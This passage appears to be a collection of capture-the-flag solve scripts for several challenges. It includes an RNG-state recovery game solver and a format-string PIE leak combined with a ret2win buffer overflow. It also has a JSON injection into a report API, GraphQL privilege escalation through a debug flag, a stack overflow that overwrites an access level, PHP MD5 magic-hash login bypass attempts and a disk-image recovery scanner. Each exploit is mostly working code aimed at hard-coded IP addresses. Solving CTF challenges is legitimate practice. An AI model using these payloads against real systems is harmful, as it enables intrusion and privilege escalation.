    sess = requests.Session()
    t0 = time.monotonic()
    resp = sess.post(f"{TARGET_URL}/api/start", json={}, timeout=10)
    resp.raise_for_status()
    data = resp.json()
    token = data["token"]
    deal = data["deal"]
    scores = data["scores"]
    print(f"Started session. Scores: {scores}")

    rng = recover_rng_state(scores, deal)
    print("Recovered RNG state and verified against opening deal!")

    # Notice: recover_rng_state returns rng AFTER consuming the 4 scores,
    # which is exact input state for Game(rng) (wait: Game.__init__ consumes 6 bags directly!)
    # Let's double check!
    # In recover_rng_state: got_scores consumed 4 outputs -> rng is positioned right at bag 0.
    # In Game.__init__: consumes OPENING_BAGS bags directly. Exact match!
    windows = solve_game(rng)
    if not windows:
        raise RuntimeError("Solver failed to find winning sequence on first try")

    # Wait until all windows are flushed (elapsed + 500 >= len(windows) * 2000)
    need_s = (len(windows) * WINDOW_MS - 350) / 1000.0
    elapsed_s = time.monotonic() - t0
    print(f"Found winning sequence in {len(windows)} windows ({sum(len(w) for w in windows)} actions) in {elapsed_s:.2f}s")
    if elapsed_s < need_s:
        wait_s = need_s - elapsed_s
        print(f"Waiting {wait_s:.2f}s for server lag windows...")
        time.sleep(wait_s)

    play = sess.post(
        f"{TARGET_URL}/api/play",
        json={"token": token, "windows": windows},
        timeout=15,
    )
    out = play.json()
    print(f"HTTP {play.status_code} | status={out.get('status')} | lines={out.get('lines')} | windows={out.get('windows')}")
    if out.get("flag"):
        print("FLAG:", out["flag"])
    else:
        print("Response:", out)


if __name__ == "__main__":
    main()
```


## 10. pwn/DYnasty — solve.py

```python
#!/usr/bin/env python3
import re
import socket
import struct
import sys

HOST = "34.100.195.217"
PORT = 5000
RET_MAIN_OFF = 0x120C
WIN_OFF = 0x1169
RET_GADGET_OFF = 0x117E


def recv_until(sock: socket.socket, marker: bytes) -> bytes:
    buf = b""
    while marker not in buf:
        chunk = sock.recv(4096)
        if not chunk:
            break
        buf += chunk
    return buf


def main():
    use_ret = "--no-ret" not in sys.argv
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        banner = recv_until(s, b"Enter input: ")
        s.sendall(b"%15$p\n")
        leak_line = recv_until(s, b"Enter input again: ")

        m = re.search(rb"0x[0-9a-fA-F]+", leak_line)
        if not m:
            raise RuntimeError(f"Failed to leak PIE address from: {leak_line!r}")

        leak = int(m.group(0), 16)
        pie_base = leak - RET_MAIN_OFF
        win = pie_base + WIN_OFF
        ret = pie_base + RET_GADGET_OFF
        print(f"Leaked: {hex(leak)} | PIE base: {hex(pie_base)} | win: {hex(win)}")

        payload = b"A" * 72
        if use_ret:
            payload += struct.pack("<Q", ret)
        payload += struct.pack("<Q", win)
        payload += b"\n"
        s.sendall(payload)

        out = b""
        while True:
            try:
                chunk = s.recv(4096)
                if not chunk:
                    break
                out += chunk
            except socket.timeout:
                break
        print(out.decode(errors="replace").strip())


if __name__ == "__main__":
    main()
```


## 11. web/404 — solve.py

```python
#!/usr/bin/env python3
"""Unlock web/404 staff triage vault via JSON injection in /api/report."""
import os
import sys
import requests

BASE = "http://34.100.195.217:8082"


def main():
    token = os.environ.get("TEAM_TOKEN")
    if not token:
        sys.exit("Set TEAM_TOKEN env var to your rCTF team token.")

    h = {"X-Team-Token": token, "Content-Type": "application/json"}
    msg = 'hi","visibility":"internal'
    r = requests.post(f"{BASE}/api/report", json={"message": msg}, headers=h, timeout=10)
    r.raise_for_status()
    data = r.json()
    print("Status:", data.get("status"))
    vault = (data.get("staff") or {}).get("vault")
    if not vault:
        sys.exit(f"Failed to unlock vault: {data}")

    vh = {"X-Team-Token": token, "X-Vault": vault}
    me = requests.get(f"{BASE}/api/vault/me", headers=vh, timeout=10).json()
    print("Team:", me.get("name"), "| count:", me.get("count"), "| rules:", me.get("rules"))
    print("Stopping before /api/vault/ruin as requested (no teams modified).")


if __name__ == "__main__":
    main()
```


## 12. web/Aetherion Dynamics — solve.py

```python
#!/usr/bin/env python3
import json
import requests

URL = "http://34.100.195.217:8083/graphql"


def main():
    s = requests.Session()

    def gql(q, variables=None):
        body = {"query": q}
        if variables is not None:
            body["variables"] = variables
        r = s.post(URL, json=body, timeout=10)
        r.raise_for_status()
        return r.json()

    r1 = gql(
        "mutation($m: String!) { updateMetadata(metadataJson: $m) { ok } }",
        {"m": json.dumps({"debug_mode": True})},
    )
    assert r1["data"]["updateMetadata"]["ok"] is True, r1

    r2 = gql("mutation { promoteToManager { newRole } }")
    assert r2["data"]["promoteToManager"]["newRole"] == "MANAGER", r2

    r3 = gql("{ companySecret }")
    print(r3["data"]["companySecret"])


if __name__ == "__main__":
    main()
```


## 13. Root — solve_pwn.py

```python

import socket
import struct
import time

HOST = "34.14.161.157"
PORT = 5001

OFFSET = 76
ACCESS_LEVEL = 1337

def exploit():
    print("[+] Shaastra ERROR 404 exploit")
    print("[+] Target:", HOST, PORT)

    # Construct payload
    payload = (
        b"A" * OFFSET
        + struct.pack("<I", ACCESS_LEVEL)
        + b"\n"
    )

    print("[+] Payload length:", len(payload))
    print("[+] Overwriting access_level:", ACCESS_LEVEL)

    try:
        s = socket.create_connection(
            (HOST, PORT),
            timeout=10
        )

        s.settimeout(3)

        print("[+] Connected successfully!")

        # Read initial prompt
        try:
            banner = s.recv(4096)
            print("\n[SERVER]", repr(banner))
        except socket.timeout:
            print("[!] No initial banner received.")

        # Send exploit
        print("[+] Sending overflow payload...")
        s.sendall(payload)

        # Receive server response
        print("\n[+] Waiting for response...\n")

        response = b""

        while True:
            try:
                chunk = s.recv(4096)

                if not chunk:
                    break

                response += chunk

                if b"}" in response:
                    break

            except socket.timeout:
                break

        print("[SERVER RESPONSE]")
        print(response.decode(errors="replace"))

        # Search flag
        import re

        match = re.search(
            rb"Shaastra\{[^}]+\}",
            response
        )

        if match:
            print("\n" + "=" * 50)
            print("[+] FLAG:", match.group().decode())
            print("=" * 50)
        else:
            print("\n[-] Flag not detected in received response.")
            print("[+] Check the complete server response above.")

        s.close()

    except ConnectionRefusedError:
        print("[-] Connection refused.")

    except socket.timeout:
        print("[-] Connection timed out.")

    except OSError as e:
        print("[-] Network error:", e)


if __name__ == "__main__":
    exploit()
```


## 14. Root — solve.py

```python

import requests
import re
import hashlib
from bs4 import BeautifulSoup
from urllib.parse import urljoin

BASE = "http://34.14.161.157:8084/"

session = requests.Session()
session.headers.update({
    "User-Agent": "Mozilla/5.0",
})

PASSWORDS = [
    "240610708",
    "QNKCDZO",
    "aabg7XSs",
    "aabC9RqS",
    "0",
    "admin",
    "password",
]

def main():
    print("[+] Connecting through Python requests...")

    r = session.get(BASE, timeout=15)

    print("[+] Status:", r.status_code)

    soup = BeautifulSoup(r.text, "html.parser")

    # Find the login form
    form = soup.find("form")

    if not form:
        print("[-] No form found")
        print(r.text[:5000])
        return

    action = urljoin(BASE, form.get("action") or BASE)
    method = form.get("method", "POST").upper()

    print("[+] Login endpoint:", action)
    print("[+] Method:", method)

    # Collect hidden fields and other form fields
    hidden = {}

    for field in form.find_all(["input", "button"]):
        name = field.get("name")
        value = field.get("value", "")

        if name and field.get("type", "").lower() == "hidden":
            hidden[name] = value

        print(
            "[FIELD]",
            name,
            "| Type:", field.get("type"),
            "| Value:", value
        )

    password_field = form.find("input", {"type": "password"})

    if not password_field:
        print("[-] Password input not found")
        return

    password_name = password_field.get("name")

    print("\n[+] Password field:", password_name)
    print("[+] Starting MD5 candidate tests...\n")

    for password in PASSWORDS:

        data = hidden.copy()
        data[password_name] = password

        digest = hashlib.md5(
            password.encode()
        ).hexdigest()

        print("=" * 55)
        print("[*] Password:", password)
        print("[*] MD5:", digest)

        try:
            if method == "GET":
                response = session.get(
                    action,
                    params=data,
                    timeout=15
                )
            else:
                response = session.post(
                    action,
                    data=data,
                    timeout=15
                )

            print("[+] HTTP:", response.status_code)
            print("[+] Final URL:", response.url)

            flag = re.search(
                r"Shaastra\{[^}]+\}",
                response.text
            )

            if flag:
                print("\n[+] FLAG FOUND:", flag.group())
                return

            print("[+] Response length:", len(response.text))

            result = BeautifulSoup(
                response.text, "html.parser"
            )

            title = result.title
            if title:
                print("[+] Title:", title.get_text(strip=True))

            # Print useful messages
            for element in result.find_all(
                ["h1", "h2", "h3", "p", "div"]
            ):
                text = element.get_text(" ", strip=True)

                if text and len(text) < 300:
                    if any(word in text.lower() for word in [
                        "wrong", "invalid", "success",
                        "welcome", "access", "flag",
                        "password", "vault", "denied"
                    ]):
                        print("[MESSAGE]", text)

            if response.history:
                print("[+] Redirect history:",
                      [x.status_code for x in response.history])

            print("[+] Cookies:", session.cookies.get_dict())

        except requests.RequestException as error:
            print("[-] Request error:", error)
            return

    print("\n[-] Candidate testing completed.")
    print("[+] No flag found yet.")
    print("[+] We need to inspect the PHP response and authentication logic.")


if __name__ == "__main__":
    main()
```


## 15. Root — recover_files.py

```python

import os
import subprocess
import re

IMAGE = "/work/partition.img"
OUTPUT = "/work/recovered"

os.makedirs(OUTPUT, exist_ok=True)

print("=" * 60)
print("[+] SCAN MANIA - RECURSIVE FILE RECOVERY")
print("=" * 60)

print("[+] Dumping filesystem using debugfs...")

result = subprocess.run(
    ["debugfs", "-R", f"rdump / {OUTPUT}", IMAGE],
    capture_output=True,
    text=True,
    timeout=120
)

print(result.stdout)
if result.stderr:
    print("[DEBUGFS]", result.stderr[:3000])

print("\n[+] Enumerating recovered files...")

for root, dirs, files in os.walk(OUTPUT):
    for name in files:
        path = os.path.join(root, name)
        try:
            size = os.path.getsize(path)
            print(f"[FILE] {path} | Size: {size}")
            
            with open(path, "rb") as f:
                data = f.read()

            text = data.decode("utf-8", errors="ignore")

            flags = re.findall(r"Shaastra\{[^}]+\}", text)
            for flag in flags:
                print("\n[+] POSSIBLE FLAG:", flag)

            for line in text.splitlines():
                if re.search(
                    r"flag|secret|password|clue|hidden|scan|mania",
                    line,
                    re.I
                ):
                    print("[INTERESTING]", line[:300])

        except Exception as e:
            print("[-] Error:", path, e)

print("\n[+] Recovery and scanning completed.")
```
